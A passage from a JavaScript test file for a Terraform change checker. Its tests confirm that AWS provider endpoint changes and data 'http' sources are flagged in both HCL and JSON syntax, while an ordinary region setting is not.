    const head = [...BASE, f("p.tf", `provider "aws" {\n  alias = "a"\n${body}}\n`)];
    expect(problems(head)).toEqual([]);
    expect(flags(head)).toEqual([
      expect.stringContaining(`p.tf: provider "aws" adds or changes ${setting};`),
    ]);
    expect(flags(head, head)).toEqual([]);
  });

  it("flags the same settings in JSON syntax", () => {
    const head = [
      ...BASE,
      f("p.tf.json", '{"provider":{"aws":{"alias":"a","endpoints":{"sts":"x"}}}}'),
      f("h.tf.json", '{"data":{"http":{"ip":{"url":"x"}}}}'),
    ];
    expect(flags(head).join("\n")).toContain("adds or changes endpoints;");
    expect(flags(head).join("\n")).toContain('data "http" "ip"');
  });

  it("leaves an ordinary provider setting alone", () => {
    const head = [
      ...BASE,
      f("p.tf", 'provider "aws" {\n  alias = "a"\n  region = "eu-west-2"\n}\n'),
    ];
    expect(flags(head)).toEqual([]);
  });
});
